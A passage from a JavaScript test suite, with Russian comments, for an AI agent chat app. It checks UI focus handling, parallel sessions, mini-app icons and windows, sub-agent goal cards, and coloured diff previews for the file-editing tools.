  assert.ok(guards.length > 100);
  assert.ok(!/inputEl\.focus|ensureComposerUsable\(true|window\.addEventListener\('focus'/.test(guards), 'клики/фокус окна не должны возвращать фокус в поле');
  assert.ok(guards.includes('MutationObserver') && guards.includes('expandIfCollapsed'));
  // После отправки сообщения поле ввода теряет фокус
  const submitFn = app.slice(app.indexOf('async function submitComposer('), app.indexOf('/* ---------- Отправка и стриминг'));
  assert.ok(submitFn.includes("inputEl.value = '';") && submitFn.includes("if (document.activeElement === inputEl) inputEl.blur();"));
  // Скриншот/вложение не переводят фокус в описание или поле ввода
  const attachFn = app.slice(app.indexOf('async function attachScreenshotDataUrl('), app.indexOf('async function captureScreenshotRegion('));
  assert.ok(attachFn.length > 100 && !/\.focus\(/.test(attachFn), 'вложение не должно ставить фокус в поля');
  // При завершении ответа и создании нового чата автофокус не возвращается
  const streamFn = app.slice(app.indexOf('function setStreaming('), app.indexOf('async function sendMessage('));
  assert.ok(!/\.focus\(|ensureComposerUsable\(true/.test(streamFn));
  const newChatFn = app.slice(app.indexOf('function newChat()'), app.indexOf('/* ---------- Рабочая папка сессии'));
  assert.ok(newChatFn.length > 100 && !/\.focus\(/.test(newChatFn));
  // Стартовая инициализация не фокусирует поле ввода
  const initFn = app.slice(app.indexOf('(async function init() {'));
  assert.ok(initFn.length > 100 && !/inputEl\.focus\(/.test(initFn));
  // Прямой клик по textarea по-прежнему работает нативно (атрибут autofocus не нужен)
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  assert.ok(html.includes('id="input"') && !/id="input"[^>]*autofocus/i.test(html));
});

test('ui: скриншот области экрана прикрепляется к сообщению и не отправляется сразу', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const start = app.indexOf('async function attachScreenshotDataUrl(');
  assert.ok(start >= 0);
  const end = app.indexOf('async function captureScreenshotRegion(', start);
  const fn = app.slice(start, end > start ? end : start + 2500);
  assert.ok(fn.includes('pendingAttachments.push(att)') && fn.includes('renderTray()'));
  assert.ok(!fn.includes('submitComposer('), 'скриншот не должен отправляться автоматически');
  assert.ok(!/\.focus\(/.test(fn), 'вложение не должно автоматически ставить фокус в поля ввода');
  assert.ok(fn.includes('Скриншот прикреплён'));
  assert.ok(html.includes('id="btnScreenshotRegion"') && html.includes('прикрепить скриншот к сообщению'));
  assert.ok(!html.includes('отправить скриншот в чат'));
});

test('ui: несколько сессий могут работать параллельно — переключение и запуск во время работы другой сессии', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  // Реестр независимых прогонов: у каждого свой fetch, DOM-транскрипт, live-статистика и очередь
  assert.ok(app.includes('const activeRuns = new Map();') && app.includes('let viewRun = null;') && app.includes('const pendingViews = new Map();'));
  assert.ok(app.includes('function currentActiveRun()') && app.includes('function isSessionRunning(sessionId)') && app.includes('function isAnyRunActive()'));
  assert.ok(app.includes('function createRunAssistantMessage(run, extra = {})') && app.includes('parentEl: run.inner,') && app.includes('sessionId: run.sessionId,'));
  assert.ok(app.includes('function genSessionId()'), 'id нового чата генерируется заранее, чтобы прогон сразу имел стабильный ключ');
  // Переключение сессий больше не блокируется во время ответа; живой транскрипт активного прогона сохраняется
  const liveStart = app.indexOf('function showLiveSessionRun(id, liveRun)');
  const openStart = app.indexOf('async function openSession(id)');
  const openEnd = app.indexOf('function newChat()', openStart);
  const liveFn = app.slice(liveStart, openStart);
  const openFn = app.slice(openStart, openEnd);
  assert.ok(liveStart >= 0 && openStart > liveStart);
  assert.ok(openFn.includes('const liveRun = activeRuns.get(id) || null;') && openFn.includes('if (liveRun) { showLiveSessionRun(id, liveRun); return; }'));
  assert.ok(liveFn.includes('mountTranscriptInner(liveRun.inner)') && liveFn.includes('setStreaming(true, liveRun)'));
  assert.ok(openFn.includes('const lateRun = activeRuns.get(id) || null;') && openFn.includes('if (lateRun) { showLiveSessionRun(id, lateRun); return; }'), 'устаревшая история не должна перекрывать только что запущенный ход');
  assert.ok(openFn.includes('for (let attempt = 0; attempt < 3; attempt++)') && openFn.includes('sessionRunEndedAt.get(id)') && openFn.includes('continue;'), 'если ход завершился во время загрузки истории — перечитываем её');
  assert.ok(!openFn.includes('Дождись окончания ответа'), 'openSession не должен блокироваться, пока другая сессия работает');
  assert.ok(openFn.includes('mountFreshInner()') && !openFn.includes("ensureInner().innerHTML = ''"), 'история новой сессии монтируется в новый контейнер, не затирая транскрипт фонового прогона');
  const newStart = app.indexOf('function newChat()');
  const newFn = app.slice(newStart, app.indexOf('/* ---------- Рабочая папка сессии', newStart));
  assert.ok(!/if \(state\.streaming\) return;/.test(newFn) && newFn.includes('viewRun = null;'), 'новый чат доступен во время работы другой сессии');
  // События фонового прогона меняют только его DOM и метаданные, не текущую сессию
  const heStart = app.indexOf('function handleEvent(ev, run)');
  const heEnd = app.indexOf('function setStreaming(', heStart);
  const heFn = app.slice(heStart, heEnd);
  assert.ok(heStart >= 0 && heFn.includes('const visible = !run || run === viewRun;'));
  assert.ok(heFn.includes('if (run) run.ui = next;') && heFn.includes('if (visible) state.activeUi = next;'));
  assert.ok(heFn.includes('startLiveModelCall(ev, run || null)') && heFn.includes('applyModelUsageMetrics(ev, run || null)'));
  assert.ok(heFn.includes('addCuratorMessage({') && heFn.includes('}, run ? run.inner : null);'));
  // Отправка: очередь только для своей сессии; другая сессия запускается сразу
  const sendStart = app.indexOf('async function sendMessage(text, attachments = [], opts = {})');
  const sendEnd = app.indexOf('/* ---------- Сессии ---------- */', sendStart);
  const sendFn = app.slice(sendStart, sendEnd);
  assert.ok(sendFn.includes('activeRuns.set(runSid, run);') && sendFn.includes('handleEvent(ev, run)') && sendFn.includes('viewRun = run;'));
  assert.ok(sendFn.includes('const visibleStart = targetSid ? (targetSid === state.sessionId && !viewRun)'));
  assert.ok(sendFn.includes('const wasVisible = run === viewRun;') && sendFn.includes('dispatchQueuedItem(nextItem)'));
  const submitStart = app.indexOf('async function submitComposer(');
  const submitFn = app.slice(submitStart, app.indexOf('/* ---------- Отправка и стриминг */', submitStart));
  assert.ok(submitFn.includes('currentActiveRun()') && submitFn.includes('isQueueDispatchingFor(curQueueSid)'));
  assert.ok(!submitFn.includes('if (state.streaming || queueDispatching.size)'), 'фоновые сессии не должны ставить сообщения текущей сессии в очередь');
  // Остановка и «Отправить сейчас» действуют только на текущую сессию
  assert.ok(app.includes('function abortCurrentRun(pendingRunNowId = null)'));
  const stopStart = app.indexOf("$('#btnStop').addEventListener('click'");
  assert.ok(stopStart >= 0 && app.slice(stopStart, stopStart + 260).includes('abortCurrentRun(null)') && !app.slice(stopStart, stopStart + 260).includes('state.controller.abort'));
  const slashStopStart = app.indexOf('async function handleStopSlashCommand()');
  assert.ok(slashStopStart >= 0 && app.slice(slashStopStart, slashStopStart + 700).includes('abortCurrentRun(null)'));
  // Очередь рассылает элементы по своим сессиям
  const dqStart = app.indexOf('async function dispatchQueuedItem(item)');
  const dqFn = app.slice(dqStart, app.indexOf('async function sendQueueNow(', dqStart));
  assert.ok(dqFn.includes('isSessionRunning(sid)') && dqFn.includes('isQueueDispatchingFor(sid)') && dqFn.includes('sessionId: sid'));
  assert.ok(dqFn.includes('queueDispatching.set(item.id, sid)'));
  // Индикатор «работает» горит у всех параллельно работающих сессий
  const workStart = app.indexOf('function isSessionWorking(s)');
  assert.ok(app.slice(workStart, workStart + 420).includes('if (activeRuns.has(s.id)) return true;'));
  // Сервер уже ведёт независимые активные сессии и отдаёт флаг running в списке
  assert.ok(srv.includes('running: activeSessions.has(s.id)') && srv.includes('activeSessions.set(session.id, session);'));
  assert.ok(srv.includes('const activeSessions = new Map();') && srv.includes('return withSessionLock(requestedSessionId, runChat);'));
});

test('miniapps: иконка при создании/обновлении, список, meta.json и инструмент create_miniapp', async () => {
  const { MiniApps, miniapps: singleton, cleanIcon } = require('../src/miniapps');
  const miniappTools = require('../src/builtin/miniapps');
  const createTool = miniappTools.find((t) => t.name === 'create_miniapp');
  assert.ok(createTool && createTool.parameters && createTool.parameters.properties.icon, 'у create_miniapp должен быть параметр icon');
  assert.match(createTool.parameters.properties.icon.description, /эмодзи|icon/i);
  assert.match(createTool.description, /иконк/i);
  assert.equal(cleanIcon('  🧮 <script>  '), '🧮 script');
  assert.equal(cleanIcon(null), '');
  const dir = tmp('miniapps');
  const store = new MiniApps(dir);
  await store.init();
  const events = [];
  store.on((ev) => events.push(ev));
  const doc = '<!doctype html><html><body><h1>Calc</h1></body></html>';
  const a = await store.save({ title: 'Калькулятор', description: 'Считает', html: doc, slug: 'calc', icon: '🧮' });
  assert.equal(a.icon, '🧮');
  assert.equal(a.slug, 'calc');
  const meta = JSON.parse(fs.readFileSync(path.join(dir, 'calc', 'meta.json'), 'utf8'));
  assert.equal(meta.icon, '🧮');
  assert.ok(events.some((e) => e.type === 'saved' && e.miniapp && e.miniapp.icon === '🧮'));
  const got = await store.get('calc');
  assert.equal(got.icon, '🧮');
  const list = await store.list();
  assert.equal(list.find((m) => m.slug === 'calc').icon, '🧮');
  // Обновление без icon сохраняет прежнюю иконку
  const a2 = await store.save({ title: 'Калькулятор 2', html: doc, slug: 'calc', overwrite: true });
  assert.equal(a2.icon, '🧮');
  // Обновление с новой иконкой (имя встроенной иконки / эмодзи / URL)
  const a3 = await store.save({ title: 'Калькулятор 2', html: doc, slug: 'calc', icon: 'clock', overwrite: true });
  assert.equal(a3.icon, 'clock');
  const a3b = await store.save({ title: 'Калькулятор 2', html: doc, slug: 'calc', icon: '/miniapps/calc/icon.png', overwrite: true });
  assert.equal(a3b.icon, '/miniapps/calc/icon.png');
  // Явная очистка иконки
  const a4 = await store.save({ title: 'Калькулятор 2', html: doc, slug: 'calc', icon: '', overwrite: true });
  assert.equal(a4.icon, '');
  // Инструмент прокидывает icon в хранилище (подменяем singleton.save, чтобы не писать в live data/)
  let captured = null;
  const origSave = singleton.save;
  singleton.save = async (args) => { captured = args; return { title: args.title, slug: args.slug, icon: args.icon || '', url: `/miniapps/${args.slug}/` }; };
  try {
    const out = await createTool.execute({ title: 'Часы', slug: 'clock', html: doc, icon: '⏱' });
    assert.equal(captured && captured.icon, '⏱');
    assert.match(out, /Иконка: ⏱/);
    assert.match(out, /Slug: clock/);
  } finally {
    singleton.save = origSave;
  }
  // Без иконки — пустая строка, карточка покажет иконку по умолчанию
  const b = await store.save({ title: 'Без иконки', html: doc, slug: 'plain' });
  assert.equal(b.icon, '');
});

test('ui: мини-приложения — виджеты на экране, окна WinBox, док запущенных и иконка (развёрнутая версия)', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const miniappsJs = fs.readFileSync(path.join(ROOT, 'src', 'miniapps.js'), 'utf8');
  const builtin = fs.readFileSync(path.join(ROOT, 'src', 'builtin', 'miniapps.js'), 'utf8');
  const agentJs = fs.readFileSync(path.join(ROOT, 'src', 'agent.js'), 'utf8');
  // Локальные ассеты WinBox (без CDN)
  const wbJs = path.join(ROOT, 'public', 'vendor', 'winbox.bundle.min.js');
  const wbCss = path.join(ROOT, 'public', 'vendor', 'winbox.min.css');
  assert.ok(fs.existsSync(wbJs) && fs.existsSync(wbCss), 'нет локальных ассетов WinBox в public/vendor');
  assert.ok(fs.readFileSync(wbJs, 'utf8').includes('WinBox.js'));
  assert.ok(html.includes('href="vendor/winbox.min.css"') && html.includes('src="vendor/winbox.bundle.min.js"'));
  assert.ok(html.indexOf('vendor/winbox.bundle.min.js') < html.indexOf('src="app.js"'));
  assert.ok(html.includes('id="appDock"') && html.includes('id="miniappWidgetLayer"') && html.includes('id="miniappWinLayer"'));
  // Только в развёрнутой версии (веб-интерфейс или полноэкранный режим Electron)
  assert.ok(app.includes('function isExpandedUi()') && app.includes('return !DOCK_MODE || !!state.appFullscreen;'));
  assert.ok(app.includes('function miniappExpandedGuard()') && app.includes('Виджеты и окна WinBox доступны в развёрнутой версии'));
  assert.ok(css.includes('body.dock:not(.app-fullscreen) .app-dock') && css.includes('body.dock:not(.app-fullscreen) .miniapp-widget-layer') && css.includes('body.dock:not(.app-fullscreen) .miniapp-win-layer'));
  assert.ok(css.includes('body.dock:not(.app-fullscreen) .miniapp-actions .mini-widget') && css.includes('body.dock:not(.app-fullscreen) .miniapp-actions .mini-winbox'));
  // Иконка: разметка, хранение, инструмент, промпт
  assert.ok(app.includes('function miniappIconHtml(') && app.includes('miniapp-icon-emoji') && app.includes('miniapp-icon-img'));
  assert.ok(app.includes('<div class="miniapp-ic">${miniappIconHtml(m, 18)}</div>'));
  assert.ok(miniappsJs.includes('function cleanIcon(') && miniappsJs.includes("icon: meta.icon || ''"));
  assert.ok(miniappsJs.includes("const finalIcon = icon !== undefined && icon !== null ? cleanIcon(icon) : cleanIcon(prev.icon || '');"));
  assert.ok(miniappsJs.includes('icon: finalIcon,'));
  assert.ok(builtin.includes("icon: { type: 'string'") && builtin.includes('icon: args.icon,'));
  assert.ok(agentJs.includes('title, description, slug, icon') && agentJs.includes('В icon укажи подходящий эмодзи'));
  // Карточка: кнопки «Виджет» и «WinBox»
  assert.ok(app.includes('class="btn mini-widget"') && app.includes('class="btn mini-winbox"'));
  assert.ok(app.includes('openMiniappWidget(m);') && app.includes('openMiniappWinBox(m);'));
  // Виджет: заголовок-перетаскивание, ручки растягивания, сохранение геометрии, сворачивание в док
  for (const needle of [
    'function openMiniappWidget(', "el.className = 'miniapp-widget'", 'data-drag', 'data-resize="e"', 'data-resize="s"', 'data-resize="se"',
    'function bindMiniappWidget(', "el.classList.add('dragging')", "el.classList.add('resizing')",
    'function clampMiniappRect(', 'const MINIAPP_LAYOUT_KEY =', 'localStorage.setItem(MINIAPP_LAYOUT_KEY',
    'function saveWidgetRect(', 'function restoreMiniappWidgets()', 'function minimizeMiniappWidget(', 'function restoreMiniappWidget(',
    'function disposeMiniappWidget(', 'pointermove', 'pointerup',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  assert.ok(css.includes('.miniapp-widget {') && css.includes('.miniapp-widget.minimized { display: none !important; }') && css.includes('.miniapp-resize-se'));
  assert.ok(css.includes('.miniapp-widget-layer { z-index: 44; }') && css.includes('.miniapp-win-layer { z-index: 45; }'));
  // Окно WinBox: все кнопки (свернуть/развернуть/на весь экран/закрыть), перетаскивание и размер от WinBox, конверсия
  for (const needle of [
    'function openMiniappWinBox(', 'new WinBox({', "class: 'miniapp-winbox'", 'root: layer', 'header: 36',
    'function toggleMiniappWindowFull(', "win.addClass('miniapp-full')", "this.g.querySelector('.wb-full')",
    "this.g.querySelector('.wb-min')", "this.g.querySelector('.wb-max')", "this.g.querySelector('.wb-close')",
    'function disposeMiniappWindow(', 'function miniappWindowRect(', 'function closeMiniapp(', 'function refreshMiniappRuntime(',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  assert.ok(css.includes('.winbox.miniapp-winbox') && css.includes('.miniapp-winbox .wb-header') && css.includes('.miniapp-winbox .wb-icon'));
  assert.ok(css.includes('.miniapp-win-layer .winbox.miniapp-winbox.min { display: none !important; }'));
  assert.ok(css.includes('.miniapp-win-layer .winbox.miniapp-winbox.miniapp-full'));
  // Dock запущенных приложений над чатом: иконка, клик — развернуть/свернуть/фокус, закрытие
  assert.ok(html.indexOf('id="appDock"') < html.indexOf('id="chat"'), 'док должен быть над чатом');
  assert.ok(app.includes('function renderMiniappDock()') && app.includes('function toggleMiniappFromDock('));
  assert.ok(app.includes("item.className = 'app-dock-item'") && app.includes('app-dock-close') && app.includes('miniappIconHtml(m, 17)'));
  for (const needle of ['.app-dock {', '.app-dock-item {', '.app-dock-item.focused {', '.app-dock-item.minimized {', '.app-dock-close {']) {
    assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  }
  // Живые обновления открытых виджетов/окон и восстановление при старте/разворачивании
  assert.ok(app.includes("refreshMiniappRuntime(d.slug, 'saved', d.miniapp || null)") && app.includes('forgetMiniappLayout(d.slug)'));
  assert.ok(app.includes('initMiniappDesktop();') && app.includes('restoreMiniappWidgets(); renderMiniappDock();'));
  const fullFn = app.slice(app.indexOf('function applyAppFullscreenUi(on)'), app.indexOf('function closeDockWinMenu()'));
  assert.ok(fullFn.includes('restoreMiniappWidgets(); renderMiniappDock();'));
});

test('ui: кнопка «Суб-агенты» расположена ниже верхней панели и не перекрывает её кнопки', () => {
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const fabBlock = css.slice(css.indexOf('.subagent-fab {'), css.indexOf('.subagent-fab:hover'));
  assert.ok(/top:\s*6\dpx/.test(fabBlock) && fabBlock.includes('right: 16px'), 'в развёрнутом виде FAB ниже верхней панели (52px)');
  // Старое правило body.dock .subagent-fab (top:10px) применялось и в полноэкранном Electron (body.dock.app-fullscreen) и перекрывало кнопки топбара
  assert.ok(!css.includes('body.dock .subagent-fab {'), 'не должно быть правила body.dock .subagent-fab без :not(.app-fullscreen)');
  assert.ok(css.includes('body.dock:not(.app-fullscreen) .subagent-fab { top: 10px; right: 10px; }'), 'в компактной dock-панели кнопка остаётся в правом верхнем углу');
  // При видимом доке мини-приложений кнопка опускается ещё ниже, чтобы не перекрывать его значки
  assert.ok(css.includes('#appDock:not(.hidden) + .subagent-fab { top: 102px; }'));
  assert.ok(css.includes('body.dock:not(.app-fullscreen) #appDock:not(.hidden) + .subagent-fab { top: 10px; right: 10px; }'));
  assert.ok(css.includes('body.dock-collapsed .subagent-fab { display: none !important; }'));
});

test('ui: блок «Цель суб-агента» — аккуратная карточка с чипами и сворачиваемым контекстом', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  assert.ok(app.includes(`target: '<circle cx="12" cy="12" r="9"/><circle cx="12" cy="12" r="5"/><circle cx="12" cy="12" r="1.2"/>'`), 'иконка target');
  // Разметка блока цели
  const fnStart = app.indexOf('function renderSubagentGoal(agent)');
  const fnEnd = app.indexOf('function updateSubagentHeader(', fnStart);
  const fn = app.slice(fnStart, fnEnd);
  assert.ok(fnStart >= 0 && fnEnd > fnStart);
  for (const needle of [
    'sub-goal-card', 'sub-goal-head', 'sub-goal-ic', 'sub-goal-label">Цель суб-агента', 'sub-goal-meta', 'sub-goal-chip',
    'sub-goal-preview', 'sub-goal-toggle-chev', 'sub-goal-body', 'sub-goal-body"${goalOpen ? \'\' : \' hidden\'}',
    "icon('target'", "icon('history', 11", "icon('folder', 11", 'sub-goal-context', 'sub-goal-context-toggle', 'aria-expanded="false"',
    'sub-goal-context-label">Контекст от основного агента', 'sub-goal-context-size', 'sub-goal-chev', "icon('chevron', 12",
    'sub-context-text" hidden', 'escapeHtml(goal', 'escapeHtml(context)',
    "ctxToggle.addEventListener('click'", "ctxBody.removeAttribute('hidden')", "ctxBody.setAttribute('hidden', '')", "ctxBox.classList.toggle('open', open)",
    "goalHead.addEventListener('click'", "goalBody.removeAttribute('hidden')", "goalBody.setAttribute('hidden', '')", 'state.subGoalOpenId = open ? agent.id : null',
    "if (!agent) { el.innerHTML = ''; return; }",
  ]) assert.ok(fn.includes(needle), 'нет в renderSubagentGoal: ' + needle);
  // По умолчанию блок цели свёрнут (state.subGoalOpenId сбрасывается при открытии/закрытии просмотра)
  assert.ok(fn.includes('const goalOpen = state.subGoalOpenId === agent.id;'));
  assert.ok(app.includes('state.subGoalOpenId = null; // блок цели у нового суб-агента по умолчанию свёрнут'));
  assert.ok(app.includes("state.subagentViewId = null;\n  state.subGoalOpenId = null;"));
  // Стили карточки: акцентная полоса, читаемый текст, чипы, сворачиваемые цель и контекст
  for (const needle of [
    '.sub-goal-card {', '.sub-goal-card::before {', '.sub-goal-head {', '.sub-goal-ic {', '.sub-goal-label {', '.sub-goal-meta {',
    '.sub-goal-preview {', '.sub-goal-toggle-chev {', '.sub-goal-body[hidden] { display: none !important; }',
    '.sub-goal-chip {', '.sub-goal-text {', '.sub-goal-context-toggle {', '.sub-goal-context-toggle:hover {',
    '.sub-goal-context.open .sub-goal-context-toggle {', '.sub-goal-context-toggle:focus-visible {',
    '.sub-goal-chev {', '.sub-goal-context.open .sub-goal-chev { transform: rotate(0deg); }',
    '.sub-goal-context .sub-context-text {', '.sub-goal-context .sub-context-text[hidden] { display: none; }',
    'body.dock:not(.app-fullscreen) .subagent-goal {',
  ]) assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  // Старый мелкий блок без карточки заменён; нативный <details> не используется (его закрытое содержимое «протекало» в Chromium)
  assert.ok(!css.includes('.subagent-goal b {') && !app.includes('<b>Цель суб-агента:</b>'));
  assert.ok(!fn.includes('<details class="sub-goal-context"') && !fn.includes('<summary>'), 'контекст сворачивается собственной кнопкой, а не <details>');
});

test('diff-preview: добавленные строки — add, удалённые — del, контекст, пропуски и обрезка', () => {
  const { buildChangePreview } = require('../src/diff-preview');
  // Правка: одна строка заменена двумя
  const c = buildChangePreview({
    path: 'src/app.js', existedBefore: true,
    before: 'const a = 1;\nconst b = 2;\nconst c = 3;\n',
    after: 'const a = 1;\nconst b = 20;\nconst b2 = 21;\nconst c = 3;\n',
  });
  assert.equal(c.path, 'src/app.js');
  assert.equal(c.created, false);
  assert.equal(c.added, 2);
  assert.equal(c.removed, 1);
  const del = c.lines.filter((l) => l.t === 'del');
  const add = c.lines.filter((l) => l.t === 'add');
  assert.equal(del.length, 1);
  assert.equal(del[0].text, 'const b = 2;');
  assert.equal(del[0].n, 2);
  assert.deepEqual(add.map((l) => l.text), ['const b = 20;', 'const b2 = 21;']);
  assert.ok(c.lines.some((l) => l.t === 'ctx' && l.text === 'const a = 1;'));
  assert.ok(c.lines.some((l) => l.t === 'ctx' && l.text === 'const c = 3;'));
  assert.equal(c.truncated, false);
  // Новый файл — все строки добавлены, created: true
  const n = buildChangePreview({ path: 'new.js', existedBefore: false, before: '', after: 'a\nb\nc\n' });
  assert.equal(n.created, true);
  assert.equal(n.added, 3);
  assert.equal(n.removed, 0);
  assert.ok(n.lines.every((l) => l.t === 'add'));
  // Без изменений — null
  assert.equal(buildChangePreview({ before: 'x\ny\n', after: 'x\ny\n', existedBefore: true }), null);
  // Большой файл: превью обрезается, счётчики полные
  const big = Array.from({ length: 600 }, (_, i) => 'line ' + (i + 1)).join('\n') + '\n';
  const b = buildChangePreview({ path: 'big.txt', existedBefore: false, before: '', after: big });
  assert.equal(b.added, 600);
  assert.equal(b.truncated, true);
  assert.ok(b.lines.length <= 220, 'строк в превью не больше лимита');
  assert.ok(b.omitted > 0);
  // Далеко разнесённые правки разделены разделителем-пропуском
  const spread = Array.from({ length: 30 }, (_, i) => 'L' + i);
  const changed = spread.slice();
  changed[2] = 'CHANGED-2';
  changed[27] = 'CHANGED-27';
  const s = buildChangePreview({ before: spread.join('\n') + '\n', after: changed.join('\n') + '\n', existedBefore: true });
  assert.equal(s.added, 2);
  assert.equal(s.removed, 2);
  assert.ok(s.lines.some((l) => l.t === 'gap'));
  assert.equal(s.lines.filter((l) => l.t === 'add').length, 2);
  assert.equal(s.lines.filter((l) => l.t === 'del').length, 2);
});

test('tools: write_file / edit_file / multi_edit возвращают change для цветного diff в карточке', async () => {
  const dir = tmp('diff-change');
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => ({}) });
  await registry.init();
  const w = await registry.execute('write_file', JSON.stringify({ path: 'a.js', content: 'const a = 1;\nconst b = 2;\n' }), {});
  assert.equal(w.ok, true, w.error);
  assert.ok(w.change && w.change.created === true && w.change.added === 2 && w.change.removed === 0, JSON.stringify(w.change && { c: w.change.created, a: w.change.added, r: w.change.removed }));
  assert.ok(w.change.lines.every((l) => l.t === 'add'));
  assert.equal(w.change.path, 'a.js');
  const e = await registry.execute('edit_file', JSON.stringify({ path: 'a.js', old_string: 'const b = 2;', new_string: 'const b = 3;\nconst c = 4;' }), {});
  assert.equal(e.ok, true, e.error);
  assert.ok(e.change && e.change.added === 2 && e.change.removed === 1 && e.change.created === false);
  assert.ok(e.change.lines.some((l) => l.t === 'del' && l.text === 'const b = 2;'));
  assert.ok(e.change.lines.some((l) => l.t === 'add' && l.text === 'const b = 3;'));
  // Ошибочная правка не даёт change
  const bad = await registry.execute('edit_file', JSON.stringify({ path: 'a.js', old_string: 'нет такой строки', new_string: 'x' }), {});
  assert.equal(bad.ok, false);
  assert.ok(!bad.change);
  // Допись в конец — только добавленные строки
  const ap = await registry.execute('write_file', JSON.stringify({ path: 'a.js', content: 'const d = 5;\n', append: true }), {});
  assert.equal(ap.ok, true, ap.error);
  assert.ok(ap.change && ap.change.added === 1 && ap.change.removed === 0);
  // multi_edit: замена строки и удаление строки
  const m = await registry.execute('multi_edit', JSON.stringify({ path: 'a.js', edits: [
    { old_string: 'const a = 1;', new_string: 'const a = 10;' },
    { old_string: 'const d = 5;\n', new_string: '' },
  ] }), {});
  assert.equal(m.ok, true, m.error);
  assert.ok(m.change && m.change.added === 1 && m.change.removed === 2, JSON.stringify(m.change && { a: m.change.added, r: m.change.removed, lines: m.change.lines }));
  assert.ok(m.change.lines.some((l) => l.t === 'add' && l.text === 'const a = 10;'));
  assert.ok(m.change.lines.some((l) => l.t === 'del' && l.text === 'const d = 5;'));
});

test('ui: карточки инструментов показывают diff — добавленные строки зелёные, удалённые красные (при раскрытии)', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const serverTools = fs.readFileSync(path.join(ROOT, 'src', 'tools.js'), 'utf8');
  const agent = fs.readFileSync(path.join(ROOT, 'src', 'agent.js'), 'utf8');
  for (const needle of [
    'function toolChangeSummaryHtml(', 'function toolChangeHtml(', 'class="tool-change"', 'tool-change-stat',
    'tc-line tc-', 'tc-add', 'tc-del', 'toolChangeSummaryHtml(ev.change)', 'toolChangeHtml(ev.change)',
    'toolChangeSummaryHtml(tc.change)', 'toolChangeHtml(tc.change)', 'if (ev.ok && ev.change)',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  // Live-карточка: diff вставляется в .tool-body (виден при раскрытии), сводка +N −M — в заголовок
  const liveStart = app.indexOf('ui.onToolResult = (ev) => {');
  const liveFn = app.slice(liveStart, app.indexOf('ui.onMemory = (results) => {', liveStart));
  assert.ok(liveFn.includes("stateEl.insertAdjacentHTML('beforebegin', statHtml)") && liveFn.includes("bodyEl.insertAdjacentHTML('afterbegin', diffHtml)"));
  // История: сохранённый change попадает в карточку
  const histStart = app.indexOf('const histTools = Array.isArray(m.toolCalls)');
  const histFn = app.slice(histStart, histStart + 2000);
  assert.ok(histFn.includes('toolChangeSummaryHtml(tc.change)') && histFn.includes('toolChangeHtml(tc.change)'));
  // Карточка суб-агента тоже показывает diff
  const subStart = app.indexOf("case 'tool_result': {", app.indexOf('function appendSubagentEvent'));
  const subFn = app.slice(subStart, subStart + 3200);
  assert.ok(subFn.includes('if (ev.ok && ev.change)') && subFn.includes('toolChangeHtml(ev.change)'));
  // Стили: зелёный фон/текст для добавленных, красный — для удалённых, контекст и разделитель
  for (const needle of [
    '.tool-change-stat {', '.tool-change {', '.tc-head {', '.tc-path {', '.tc-badge {', '.tc-lines {', '.tc-line {',
    '.tc-no {', '.tc-sign {', '.tc-code {', '.tc-line.tc-add {', '.tc-line.tc-add .tc-code {', '.tc-line.tc-del {',
    '.tc-line.tc-del .tc-code {', '.tc-line.tc-ctx .tc-code {', '.tc-line.tc-gap {', '.tc-more {',
  ]) assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  assert.ok(css.includes('.tc-line.tc-add { background: rgba(46, 160, 67, .13); background: color-mix(in srgb, var(--green) 15%, transparent);') && css.includes('.tc-line.tc-del { background: rgba(248, 81, 73, .13); background: color-mix(in srgb, var(--red) 15%, transparent);'));
  // Цвета текста diff подстраиваются под тему (светлая/тёмная) через color-mix с --green/--red и --text
  assert.ok(css.includes('.tc-line.tc-add .tc-code { color: color-mix(in srgb, var(--green) 48%, var(--text) 52%); }') && css.includes('.tc-line.tc-del .tc-code { color: color-mix(in srgb, var(--red) 48%, var(--text) 52%); }'));
  // Сервер считает diff для файловых инструментов и кладёт в событие и историю
  assert.ok(serverTools.includes("const DIFF_PREVIEW_TOOLS = new Set(['write_file', 'edit_file', 'multi_edit']);") && serverTools.includes('buildChangePreview({') && serverTools.includes('out.change = change;'));
  assert.ok(agent.includes('if (out.ok && out.change) entry.change = out.change;') && agent.includes('...(out.ok && out.change ? { change: out.change } : {})'));
  assert.ok(fs.existsSync(path.join(ROOT, 'src', 'diff-preview.js')));
});

test('ui: окно настроек — широкое с боковой панелью, вкладка «Общие»: акценты, язык, параметры агента', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  // Разметка: боковая панель, раздел «Общие» первым, акценты/язык/параметры агента
  for (const needle of [
    'class="settings-shell"', 'class="settings-side"', 'class="settings-main"',
    'data-stab="general"', 'id="setPaneGeneral" data-pane="general"',
    'id="setThemeChoice"', 'data-theme-choice="light"', 'data-theme-choice="dark"',
    'id="setAccentSwatches"', 'id="setAccentColor"', 'id="btnAccentReset"', 'id="setAccentValue"',
    'id="setUiLang"', 'id="setAgentLang"', 'id="setTemperature"', 'id="setEffortChoice"', 'id="setMaxSteps"',
